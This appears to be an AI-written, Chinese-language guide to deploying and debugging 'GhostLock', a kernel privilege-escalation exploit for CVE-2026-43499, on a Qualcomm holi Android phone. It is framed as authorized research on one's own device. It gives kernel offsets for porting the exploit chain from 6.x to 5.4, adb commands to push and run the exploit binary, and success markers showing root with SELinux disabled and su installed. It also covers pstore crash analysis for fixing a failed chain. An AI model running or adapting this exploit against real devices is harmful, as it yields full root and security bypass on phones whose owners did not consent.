# GhostLock PoC — holi/SM4350 运行与 pstore 调试指南

> **适用范围**：仅用于你在自有设备上做 CVE-2026-43499 授权安全研究。
> 内核漏洞利用有变砖/数据丢失风险，请提前备份。

---

## 0. 先看现实：能否直接在你的设备上跑通？

我在编译前做了严格的兼容性核对，结论必须如实告诉你：

| 项目 | 本地 holi (5.4.210) | CyberMeowfia PoC (6.x GKI) | 影响 |
|---|---|---|---|
| `configfs_read_iter` | ❌ 不存在 | ✅ 依赖 | CFI 读原语失效 |
| `copy_splice_read` | ❌ 不存在 | ✅ 依赖 | splice 路由失效 |
| `configfs_write_iter` | ❌ 不存在 | ✅ 依赖 | 写原语失效 |
| `selinux_blob_sizes` | ❌ 不存在 | ✅ 依赖 | 需走 `cred->security` 直写 |
| `nf_loggers[]` | ❌ 不存在 | ✅ KASLR 锚点 | 需改用 `nfulnl_logger` |
| `task_struct.cred` | `0x7e8` | `0x838` | 偏移完全不同 |
| `fops.unlocked_ioctl` | `0x48` | `0x50` | 偏移不同 |
| `kmalloc_caches` | 3 类 cache | 4 类 (含 cgroup) | slab 喷溅几何不同 |
| `CONFIG_CFI_CLANG` | 未启用 | 启用 | 5.4 **更简单**（无 CFI 绕过需求） |
| `CONFIG_PANIC_ON_OOPS` | **y** | n | 一次 OOPS = 立即重启 |

**结论**：
- 编译出的 ELF 是真实可执行的 aarch64 二进制，**语法/链接层面完全通过**；
- 但**直接照搬上游利用链在 5.4 上大概率无法成功提权**，因为利用链的 5 个关键符号和堆布局是 6.x GKI 专有。
- 你之前拿到的 `target.h` 偏移是正确的（我已逐项核对 48 项可映射），但**光有偏移不够**——还需要按 `PoC_ADAPTATION.md` 改写利用链的 CFI 路由部分。

换句话说：**偏移提取这一步（你之前的工作）已经完成且正确；剩余工作是把利用链从 6.x 降维到 5.4**。

---

## 1. 产物清单

| 文件 | 用途 |
|---|---|
| `poc-holi/build/holi/bin/ghostlock_holi` | 独立可执行 ELF（PIE，直接运行） |
| `poc-holi/build/holi/bin/preload.so` | LD_PRELOAD 版（原上游用法） |
| `poc-holi/src/targets/holi/target.h` | 注入了本地 5.4 偏移的 target |
| `kaslr_resolve.c` / `kaslr_resolve_aarch64` | KASLR 运行时解析模块 |
| `kallsyms_from_bootimg.py` | 从 boot.img 离线重建 kallsyms（已修复 VA39 bug） |

校验 ELF：
```bash
file poc-holi/build/holi/bin/ghostlock_holi
# ELF 64-bit LSB pie executable, ARM aarch64, interpreter /system/bin/linker64
```

---

## 2. 手机端运行步骤

### 2.1 前置检查（ADB，无需 root）

```bash
adb devices                          # 确认设备已授权调试
adb shell getprop ro.product.device  # 应为 holi
adb shell getprop ro.boot.verifiedbootstate   # 确认 bootloader 状态
adb shell uname -a                   # 应为 5.4.210-perf+
adb shell cat /proc/sys/kernel/kptr_restrict   # 通常=2
adb shell cat /proc/sys/kernel/random/boot_id  # 确认可读
```

### 2.2 推送产物

```bash
adb push poc-holi/build/holi/bin/ghostlock_holi /data/local/tmp/
adb push kaslr_resolve_aarch64 /data/local/tmp/
adb push kallsyms_from_bootimg.py /data/local/tmp/   # Python 版按需
adb shell chmod 755 /data/local/tmp/ghostlock_holi /data/local/tmp/kaslr_resolve_aarch64
```

### 2.3 先验证 KASLR 解析（安全，不触发漏洞）

```bash
adb shell /data/local/tmp/kaslr_resolve_aarch64
```

观察输出：
- 若 `text_base` 非 `0xffffff8008080000`，说明 KASLR 生效，模块已正确算出 slide；
- 若回退到 `KIMAGE_TEXT_BASE` 且打印 WARNING，说明 `kptr_restrict=2` 且 boot_id 未被污染——此时必须先跑通 PoC 的写原语，让 `nfulnl_logger` 指针泄露到 `boot_id` 才能拿 slide。

### 2.4 运行 exploit（会触发内核漏洞，可能重启）

```bash
# 建议熄屏、插电、关闭后台敏感应用
adb shell
cd /data/local/tmp
taskset 0f ./ghostlock_holi 2>&1 | tee exploit.log
```

Termux 用户：把文件放进 `$HOME`，`termux-chroot` 或直接 `chmod +x` 后运行；注意 Termux 默认 `kptr_restrict` 行为相同。

**成功标志**：日志出现 `root=1 uid=0->0 selinux=1->0` 且 `install_embedded_su ok=1`。

---

## 3. PANIC_ON_OOPS 触发后的 pstore 调试

你的内核 `CONFIG_PANIC_ON_OOPS=y` 且 `CONFIG_PSTORE_RAM=y`，holi DTS 中 ramoops 节点：

```
qcom: ramoops {
    compatible = "ramoops";
    reg = <0x0 0xd0000000 0x0 0x200000>;   /* 物理 0xd0000000, 2MB */
    pmsg-size = <0x200000>;
    mem-type = <2>;
};
```

### 3.1 重启后读取 pstore

普通 adb（无需 root）通常可读：

```bash
adb shell ls -la /sys/fs/pstore/
adb shell cat /sys/fs/pstore/dmesg-ramoops-0 > pstore_after_crash.txt
# 若有多个:
adb shell 'for f in /sys/fs/pstore/dmesg-ramoops-*; do echo ===$f===; cat $f; done' > pstore_all.txt
```

若 `/sys/fs/pstore` 为空或未挂载：
```bash
adb shell mount -t pstore pstore /sys/fs/pstore 2>/dev/null
adb shell dmesg | tail -100
```

### 3.2 从崩溃日志定位问题

在 `pstore_after_crash.txt` 里按优先级找：

| 关键词 | 含义 | 对应修复 |
|---|---|---|
| `Unable to handle kernel paging request` | 访问了错误地址 | 检查 `target.h` 里对应符号偏移是否用错版本 |
| `Oops: 0000 [#1] PREEMPT SMP` | 空指针解引用 | 多为 `NOT_FOUND` 符号填 0 导致（见 PoC_ADAPTATION） |
| `BUG: unable to handle kernel NULL pointer` | fake 对象地址算错 | 检查 `LOCK_OFF/W0_OFF/FOPS_OFF` 页内布局 |
| `general protection fault` | fake fops 被写坏 | `FOPS_IOCTL_OFF` 5.4 应为 `0x48`（已修正） |
| `rtmutex: ... pi_blocked_on` | UAF 链未成功 | 核对 `TASK_PI_BLOCKED_ON_OFF=0x8d8` |
| `Kernel panic - not syncing: Fatal exception` | PANIC_ON_OOPS 触发 | 上面某一行的根因 |

### 3.3 串口日志（若有硬件串口）

holi DTS alias `serial0 = &qupv3_se9_2uart`。若有调试板：

```bash
# 主机端
minicom -D /dev/ttyUSB0 -b 115200
```

内核启动参数需含 `console=ttyMSM0,115200n8`（QCOM ARM64 常见），可在 pstore 的 `cmdline` 文件确认：
```bash
adb shell cat /sys/fs/pstore/cmdline-ramoops-0
```

### 3.4 调试流程建议

1. **先跑 `kaslr_resolve_aarch64`**：若 KASLR 解析就崩，问题在偏移基址，别往下走。
2. **分段验证**：先只跑 slide 泄露（PoC 的 `slide_leak_kernel_base`），确认能拿到 `kaslr_base`；再跑 fops 写；最后跑 root。
3. **每次崩溃后立刻抓 pstore**：PANIC_ON_OOPS 会在 5 秒内重启（`CONFIG_PANIC_TIMEOUT=5`），ramoops 内容会被下次启动覆盖，务必第一时间 `adb shell cat /sys/fs/pstore/*`。
4. **对照 `PoC_ADAPTATION.md`** 逐项检查 5.4 与 6.x 的差异项。

---

## 4. 风险与注意

- 每次失败都可能重启；反复尝试可能损坏 `/data` 中的 wallpaper/su 安装逻辑（PoC 会尝试写 `/data/system/users/0/wallpaper`），建议先备份。
- `CONFIG_PANIC_ON_OOPS=y` 意味着**没有"软失败"**，一次写错地址就是硬重启，调试必须靠 pstore。
- 若设备解锁状态允许，刷入带 `CONFIG_PANIC_ON_OOPS=n` 的自编译内核做调试会大幅降低难度（你已有 `build_full_kernel.sh` 可改 config）。
